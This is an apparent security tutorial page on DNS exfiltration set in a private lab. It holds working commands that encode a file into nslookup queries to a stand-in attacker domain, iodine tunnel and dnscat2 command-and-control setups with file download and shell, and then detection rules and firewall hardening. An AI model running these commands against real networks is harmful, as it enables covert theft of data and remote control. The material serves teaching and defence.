---
title: "DNS Exfiltration — Smuggling Data Through Name Queries"
date: 2026-12-22
description: "How DNS, the one protocol almost always allowed through the firewall, can be turned into a data exfiltration channel. From manual subdomain encoding to full tunnels with iodine and dnscat2, plus detection and mitigation."
category: exfil
os: [linux]
difficulty: medium
mitre_tactic: TA0010
mitre_technique: T1048.003
tags: [dns, exfil, tunneling, dnscat2, iodine, exfiltration]
status: published
lang: en
lang_original: pt
titleEn: "DNS Exfiltration — Smuggling Data Through Name Queries"
descriptionEn: "How DNS, the one protocol almost always allowed through the firewall, can be turned into a data exfiltration channel — from manual encoding to full tunnels — plus detection and mitigation."
---

<div class="callout callout-danger">
  <div class="callout-title">☠ FOR AUTHORIZED USE ONLY</div>
  <div class="callout-body">
    Everything below is intended exclusively for your own lab environments or
    engagements with written authorization. Exfiltrating data from third-party
    networks is a crime. The domains, IPs and credentials here are fictional.
  </div>
</div>

## What Is DNS Exfiltration?

Almost every corporate network blocks outbound traffic aggressively — except DNS. Resolving names is essential, so port 53 (UDP and TCP) is usually open, often with no content inspection. That implicit trust is exactly what DNS exfiltration abuses: instead of asking for the IP of a legitimate site, the attacker encodes chunks of stolen data inside the queried name itself (`ZXhmaWx0cmFkbw.evil-lab.example`) and sends them to a name server they control. The authoritative server logs every query, reassembles the fragments and reconstructs the original file.

The channel is slow and noisy in volume, but extremely stealthy in availability: it works even when everything else is blocked, and it frequently crosses proxies and NATs without any effort.

> **MITRE ATT&CK:** Maps to [T1048.003 — Exfiltration Over Unencrypted Non-C2 Protocol](https://attack.mitre.org/techniques/T1048/003/) under the Exfiltration tactic (TA0010).

---

## Lab Setup

Build an isolated lab with two VMs on a private network (e.g. `10.0.50.0/24`):

- **Attacker / authoritative server** — `10.0.50.10`, controls the lab domain `evil-lab.example`.
- **Victim** — `10.0.50.20`, a machine that can only egress over port 53.

Delegate the test domain on the lab's internal resolver by pointing the NS record of `evil-lab.example` at `10.0.50.10`. Tools used, all public:

```bash
# On the attacker server
sudo apt install dnsutils iodine
pip install dnscat2  # or the official Ruby binary
```

<div class="callout callout-warn">
  <div class="callout-title">⚠ WARNING</div>
  <div class="callout-body">
    Never point a real domain or use public resolvers (8.8.8.8) for these tests.
    Keep everything inside the lab's 10.0.50.0/24 network.
  </div>
</div>

---

## Step 1 — Manual Proof of Concept with `nslookup`

Before reaching for tools, understand the mechanism. A DNS label accepts up to 63 characters and an FQDN up to 253. We take a small file, encode it in Base32 (DNS-safe, no invalid characters) and slice it into pieces:

```bash
# On the victim — sample file with a fictional "credential"
echo "api_key=SK-LAB-EXEMPLO-0001" > /tmp/segredo.txt

# Base32 removes characters forbidden in DNS labels
B32=$(base32 -w0 /tmp/segredo.txt | tr -d '=')
echo "$B32"
```

Slice into 30-character blocks and fire one query per block, numbering the sequence:

```bash
i=0
echo "$B32" | fold -w30 | while read chunk; do
  nslookup "${i}.${chunk}.evil-lab.example" 10.0.50.10 >/dev/null 2>&1
  i=$((i+1))
done
```

On the authoritative server, capture the incoming queries:

```bash
sudo tcpdump -i eth0 -n port 53 -l | grep evil-lab.example
```

You will see the labels arriving in order. To reassemble, extract the blocks from the logs, sort by index and decode:

```bash
# On the server — reconstruction from the captured labels
cat consultas.log | awk -F. '{print $1" "$2}' | sort -n | awk '{print $2}' \
  | tr -d '\n' | base32 -d
# Output: api_key=SK-LAB-EXEMPLO-0001
```

That is the raw principle. Tools automate fragmentation, acknowledgement and flow control.

---

## Step 2 — A Full Tunnel with `iodine`

`iodine` creates an IP network interface on top of DNS queries, giving you a bidirectional tunnel. On the authoritative server:

```bash
# -f keeps it in foreground; 172.16.99.1 is the tunnel network
sudo iodined -f -c -P SenhaLabEXEMPLO 172.16.99.1 evil-lab.example
```

On the victim, connect using the resolver the network allows:

```bash
sudo iodine -f -P SenhaLabEXEMPLO -r 10.0.50.10 evil-lab.example
```

Once established, a `dns0` interface appears on both sides. Now any IP traffic can travel encapsulated in DNS — including a reverse SSH:

```bash
# From the victim, through the tunnel (172.16.99.1 = server endpoint)
ssh -D 1080 operador@172.16.99.1
```

```text
[iodine] Opened dns0
[iodine] Testing raw UDP data to the server (skip with -r)
[iodine] Server tunnel IP is 172.16.99.1
[iodine] Connection setup complete, transmitting data.
```

Throughput is modest (tens of KB/s), enough for interactive shells and for draining small files.

---

## Step 3 — A C2 Channel with `dnscat2`

When the goal is a resilient command-and-control channel rather than raw IP, `dnscat2` is the de facto standard. It encrypts the session and tolerates the packet loss typical of DNS. Server:

```bash
ruby dnscat2.rb --dns "domain=evil-lab.example,host=10.0.50.10" \
  --secret=SegredoLabEXEMPLO
```

Client on the victim:

```bash
./dnscat2 --secret=SegredoLabEXEMPLO evil-lab.example
```

In the server console, interact with the session and pull a file:

```text
dnscat2> windows
0 :: command session (lab-victim)
dnscat2> window -i 1
command (lab-victim) 1> download /tmp/segredo.txt loot.txt
command (lab-victim) 1> shell
```

Even without controlling the full domain, if there is any reachable recursive resolver, the queries eventually find your authoritative server — which is why the technique is so hard to contain with egress rules alone.

---

## Detection & Mitigation

### Indicators for the Blue Team

| Indicator | Source | Detection logic |
|---|---|---|
| Anomalous query volume to a single domain | Resolver logs / Zeek | > 50 queries/min to the same parent domain |
| Long, high-entropy labels | DNS logs | Average label length > 25 and high Shannon entropy |
| Unusual record types (TXT, NULL, bursts of CNAME) | Resolver | Predominance of TXT/NULL from one client host |
| Unique subdomains never repeated | Passive DNS | High NXDOMAIN ratio and names never revisited |
| Newly registered domain with no reputation | Threat intel | Domain age < 30 days |

A simplified Zeek rule for name entropy:

```text
event dns_request(c: connection, msg: dns_msg, query: string, qtype: count, qclass: count) {
  local labels = split_string(query, /\./);
  if ( |labels[0]| > 25 )
    NOTICE([$note=DNS::High_Entropy_Label, $conn=c, $msg=query]);
}
```

### Fixes and Hardening

```bash
# 1. Force all resolution through internal resolvers and block the rest
iptables -A OUTPUT -p udp --dport 53 ! -d 10.0.50.53 -j DROP
iptables -A OUTPUT -p tcp --dport 53 ! -d 10.0.50.53 -j DROP

# 2. Enable query logging on the resolver (BIND)
#    in named.conf.options:
#      logging { channel q { file "/var/log/named/queries.log"; }; category queries { q; }; };
```

Complementary measures: DNS inspection on a next-generation firewall, per-client rate limits, blocking outbound `NULL`/`TXT` types when there is no legitimate use, and monitoring newly registered domains via threat intel feeds. No single rule solves it — the signal is in the aggregate behavior, not in one query.

---

## Summary

| Stage | Action | Tool |
|---|---|---|
| 1 | Manual PoC: Base32 + sliced queries | `base32`, `nslookup`, `tcpdump` |
| 2 | Bidirectional IP tunnel over DNS | `iodine` / `iodined` |
| 3 | Encrypted, resilient C2 channel | `dnscat2` |
| Defense | Restricted egress + logging + entropy detection | `iptables`, BIND, Zeek |

DNS exfiltration thrives on the blind trust placed in port 53. Treating DNS as a protocol that also needs inspection, logging and egress restriction is what closes this channel.

<div class="callout callout-danger">
  <div class="callout-title">☠ Legal Notice</div>
  <div class="callout-body">
    This material is educational and defense-oriented. Use it exclusively on
    your own systems or with formal written authorization. KBM Security is not
    responsible for any misuse of the techniques described here.
  </div>
</div>
